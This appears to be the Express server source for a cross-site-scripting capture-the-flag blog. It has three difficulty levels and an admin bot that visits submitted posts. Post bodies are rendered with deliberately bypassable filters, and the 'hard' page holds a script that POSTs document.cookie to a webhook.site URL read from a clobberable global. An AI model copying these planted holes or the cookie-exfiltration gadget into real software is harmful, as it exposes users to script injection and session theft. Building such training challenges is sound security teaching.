import express, { type Request, type Response } from 'express';
import { config, type Challenge } from './config.js';
import { createPost, findPost } from './posts.js';
import { createForm, escapeHtml, home, postPage, visitForm } from './render.js';
import { visitPost } from './bot.js';

const app = express();
app.use(express.urlencoded({ extended: false, limit: '32kb' }));
app.use(express.static('public'));

const challenges = new Set<Challenge>(['easy', 'harder', 'hard']);
const isChallenge = (value: string): value is Challenge => challenges.has(value as Challenge);
const fields = (request: Request): { title: string; author: string; body: string } => ({
  title: String(request.body.title ?? ''),
  author: String(request.body.author ?? ''),
  body: String(request.body.body ?? ''),
});

const weakFilter = (value: string): string => value
  .replaceAll(/<\s*script/gi, '')
  .replaceAll(/onerror\s*=/gi, '')
  .replaceAll(/onload\s*=/gi, '');

const hardFilter = (value: string): string => value
  .replaceAll(/<\s*script/gi, '')
  .replaceAll(/\bon\w+\s*=/gi, '');

app.get('/', (_request, response) => response.type('html').send(home()));
app.get('/healthz', (_request, response) => response.status(200).json({ status: 'ok' }));
app.get('/visit', (_request, response) => response.type('html').send(visitForm()));
app.get('/posts/:challenge/new', (request, response) => {
  if (!isChallenge(request.params.challenge)) return response.status(404).send('Unknown challenge');
  return response.type('html').send(createForm(request.params.challenge));
});

app.post('/posts/:challenge/create', (request, response) => {
  const challenge = request.params.challenge;
  if (!isChallenge(challenge)) return response.status(404).send('Unknown challenge');
  const input = fields(request);
  if (!input.title || !input.author || !input.body) return response.status(400).send('All fields are required');
  if (challenge === 'harder') input.body = weakFilter(input.body);
  if (challenge === 'hard') input.body = hardFilter(input.body);
  const post = createPost(challenge, input.title, input.author, input.body);
  return response.redirect(`/posts/${challenge}/${post.id}`);
});

app.get('/posts/:challenge/:id', (request, response) => {
  const challenge = request.params.challenge;
  if (!isChallenge(challenge)) return response.status(404).send('Unknown challenge');
  const post = findPost(challenge, request.params.id);
  if (!post) return response.status(404).send('Post not found');
  let body = post.body;
  let script = '';
  if (challenge === 'easy' || challenge === 'harder') {
    body = challenge === 'easy' ? post.body : post.body;
  } else {
    script = `<script>
      const challenge = window.challenge;
      if (challenge && typeof challenge.value === 'string' && challenge.value.startsWith('https://webhook.site/')) {
        fetch(challenge.value, { method: 'POST', mode: 'no-cors', body: document.cookie });
      }
    </script>`;
  }
  return response.type('html').send(postPage(post, body, script));
});

async function verifyTurnstile(token: string, remoteIp?: string): Promise<boolean> {
  if (config.turnstileMode === 'development') {
    return token === config.developmentTurnstileToken || token.length > 0;
  }
  if (!config.turnstileSecret) return false;
  const payload = new URLSearchParams({ secret: config.turnstileSecret, response: token });
  if (remoteIp) payload.set('remoteip', remoteIp);
  const verification = await fetch('https://challenges.cloudflare.com/turnstile/v0/siteverify', {
    method: 'POST',
    headers: { 'content-type': 'application/x-www-form-urlencoded' },
    body: payload,
  });
  if (!verification.ok) return false;
  const result = await verification.json() as { success?: boolean };
  return result.success === true;
}

app.post('/visit', async (request, response) => {
  const wantsHtml = request.get('accept')?.includes('text/html') === true;
  const challenge = String(request.body.challenge ?? '');
  const id = String(request.body.id ?? '');
  const token = String(request.body.token ?? '');
  if (!isChallenge(challenge) || !id || !token) {
    if (wantsHtml) return response.status(400).type('html').send(visitForm('Challenge, post UUID, and Turnstile token are required.'));
    return response.status(400).json({ error: 'challenge, id and token are required' });
  }
  const validToken = await verifyTurnstile(token, request.ip);
  if (!validToken) {
    if (wantsHtml) return response.status(403).type('html').send(visitForm('Turnstile verification failed.'));
    return response.status(403).json({ error: 'Turnstile verification failed' });
  }
  try {
    await visitPost(challenge, id);
    if (wantsHtml) return response.type('html').send(visitForm('The site has been visited by admin.'));
    return response.json({ message: 'The site has been visited by admin' });
  } catch (error) {
    console.error('visit failed', error);
    if (wantsHtml) return response.status(502).type('html').send(visitForm('The admin bot could not visit this post.'));
    return response.status(502).json({ error: 'Bot visit failed' });
  }
});

app.listen(config.port, () => console.log(`Blog CTF listening on port ${config.port}`));
export { app };
